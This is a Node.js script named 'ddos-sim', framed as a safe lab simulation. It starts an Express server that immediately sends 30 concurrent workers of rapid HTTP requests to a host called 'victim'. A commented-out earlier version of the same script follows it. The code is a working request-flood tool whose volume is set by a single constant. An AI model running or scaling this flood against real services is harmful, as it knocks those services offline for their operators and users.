#!/usr/bin/env node
// ddos-sim — SAFE simulation; run only in isolated lab
// Express server wrapper that auto-starts attack on launch

const express = require('express');
const http = require('http');
const os = require('os');

const app = express();

const TARGET = 'http://victim:3000';
// const TOTAL_REQUESTS = 10000;
const TOTAL_REQUESTS = 10;
const CONCURRENCY = 30;
const RATE_MS = 0.5;

let requestsSent = 0;
let stopRequested = false;

console.log(`ddos-sim starting on host ${os.hostname()}`);
console.log(`Target: ${TARGET} total_requests:${TOTAL_REQUESTS} concurrency:${CONCURRENCY} rate_ms:${RATE_MS}`);
console.log('\n*** SAFETY: Run only in an isolated host-only/internal lab network. Do NOT run on the public Internet. ***\n');

async function doRequest() {
  try {
    console.log("Requesting URL:", TARGET);
    const res = await fetch(TARGET);
    const statusCode = res.status;
    const bodyPreview = await res.text();
    console.log("Response status:", statusCode);
    console.log("Response body preview:", bodyPreview.slice(0, 200));
    return { ok: res.ok, statusCode };
  } catch (e) {
    console.log("Request failed:", e.message);
    console.log(e);
    return { ok: false };
  }
}

function sleepApprox(ms) {
  if (ms <= 0) return Promise.resolve();
  if (ms < 1) {
    return new Promise(resolve => setImmediate(resolve));
  }
  return new Promise(resolve => setTimeout(resolve, Math.round(ms)));
}

async function worker(id) {
  let localCount = 0;
  while (!stopRequested) {
    if (requestsSent >= TOTAL_REQUESTS) break;

    requestsSent++;
    localCount++;

    await doRequest();
    await sleepApprox(RATE_MS);

    if ((localCount & 0x3FF) === 0) await new Promise(r => setImmediate(r));
  }

  for (let i = 0; i < 5; i++) {
    if (requestsSent >= TOTAL_REQUESTS) break;
    requestsSent++;
    await doRequest();
  }

  console.log(`worker ${id} done (local requests: ${localCount})`);
}

async function main() {
  const workers = [];
  for (let i = 0; i < CONCURRENCY; i++) {
    workers.push(worker(i));
  }

  await Promise.all(workers);

  console.log('\nSimulation finished — total requests sent:', requestsSent);
  // process.exit(0);
}

process.on('SIGINT', () => {
  console.log('\nReceived SIGINT — stopping simulation...');
  stopRequested = true;
});

// Start Express server
const PORT = process.env.PORT || 3003;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Express server listening on port ${PORT}`);
  console.log('Starting attack...\n');
  
  // Start the attack immediately
  main().catch(err => {
    console.error('Fatal error:', err);
    process.exit(1);
  });
});



// #!/usr/bin/env node
// // ddos-sim — SAFE simulation; run only in isolated lab
// // Fixed parameters (no CLI args):
// // Target: http://localhost:300/
// // Concurrency: 30 workers
// // Total requests: 10000 (distributed across workers)
// // Per-request delay per worker: ~0.5 ms (approx; Node timers are millisecond granularity)
 
// const http = require('http');
// const os = require('os');
 
// const TARGET = 'http://victim:80';
// // const TOTAL_REQUESTS = 100000; // total across all workers
// const TOTAL_REQUESTS = 10; // total across all workers
// const CONCURRENCY = 30;       // number of workers
// const RATE_MS = 0.5;          // target delay (ms) between requests per worker (approx)
 
// let requestsSent = 0;
// let stopRequested = false;
 
// console.log(`ddos-sim starting on host ${os.hostname()}`);
// console.log(`Target: ${TARGET} total_requests:${TOTAL_REQUESTS} concurrency:${CONCURRENCY} rate_ms:${RATE_MS}`);
// console.log('\n*** SAFETY: Run only in an isolated host-only/internal lab network. Do NOT run on the public Internet. ***\n');
 
// // function doRequest() {
// //   return new Promise(resolve => {
// //     try {
// //       const parsed = new URL(TARGET);
// //       const opts = {
// //         hostname: parsed.hostname,
// //         port: parsed.port || (parsed.protocol === 'https:' ? 443 : 80),
// //         path: parsed.pathname + parsed.search,
// //         method: 'GET',
// //         timeout: 2000
// //       };
// //       console.log(`sending request to `, opts);
 
// //       const req = http.request(opts, (res) => {
// //         // consume and ignore body
// //         res.on('data', () => {});
// //         res.on('end', () => resolve({ ok: true, statusCode: res.statusCode }));
// //       });
 
// //       req.on('error', () => resolve({ ok: false }));
// //       req.on('timeout', () => { req.destroy(); resolve({ ok: false, timeout: true }); });
// //       req.end();
// //       console.log(`done request`);
// //     } catch (e) {
// //       resolve({ ok: false });
// //     }
// //   });
// // }
 
// async function doRequest() {
//   try {
//     console.log("Requesting URL:", TARGET);
//     const res = await fetch(TARGET);
//     const statusCode = res.status;
//     // Consume body to enable logging without affecting downstream logic
//     const bodyPreview = await res.text();
//     console.log("Response status:", statusCode);
//     console.log("Response body preview:", bodyPreview.slice(0, 200));
//     return { ok: res.ok, statusCode };
//   } catch (e) {
//     console.log("Request failed:", e.message);
//     return { ok: false };
//   }
// }

// // Helper to approximate a fractional millisecond pause.
// // Node timers have millisecond resolution; for RATE_MS < 1 we yield with setImmediate occasionally.
// function sleepApprox(ms) {
//   if (ms <= 0) return Promise.resolve();
//   if (ms < 1) {
//     // yield to event loop; do this a few times to approximate a tiny delay
//     return new Promise(resolve => setImmediate(resolve));
//   }
//   return new Promise(resolve => setTimeout(resolve, Math.round(ms)));
// }
 
// async function worker(id) {
//   let localCount = 0;
//   while (!stopRequested) {
//     // Stop if we've dispatched all requests
//     if (requestsSent >= TOTAL_REQUESTS) break;
 
//     // Claim one request slot (simple atomic-ish increment)
//     requestsSent++;
//     localCount++;
 
//     await doRequest();
 
//     // approximate delay
//     await sleepApprox(RATE_MS);
 
//     // occasionally yield to event loop loop so other workers can check counter
//     if ((localCount & 0x3FF) === 0) await new Promise(r => setImmediate(r));
//   }
 
//   // small drain after stopping
//   for (let i = 0; i < 5; i++) {
//     if (requestsSent >= TOTAL_REQUESTS) break;
//     requestsSent++;
//     await doRequest();
//   }
 
//   console.log(`worker ${id} done (local requests: ${localCount})`);
// }
 
// async function main() {
//   const workers = [];
//   for (let i = 0; i < CONCURRENCY; i++) {
//     workers.push(worker(i));
//   }
 
//   await Promise.all(workers);
 
//   console.log('\nSimulation finished — total requests sent:', requestsSent);
//   process.exit(0);
// }
 
// process.on('SIGINT', () => {
//   console.log('\nReceived SIGINT — stopping simulation...');
//   stopRequested = true;
// });
 
// main().catch(err => {
//   console.error('Fatal error:', err);
//   process.exit(1);
// });
 
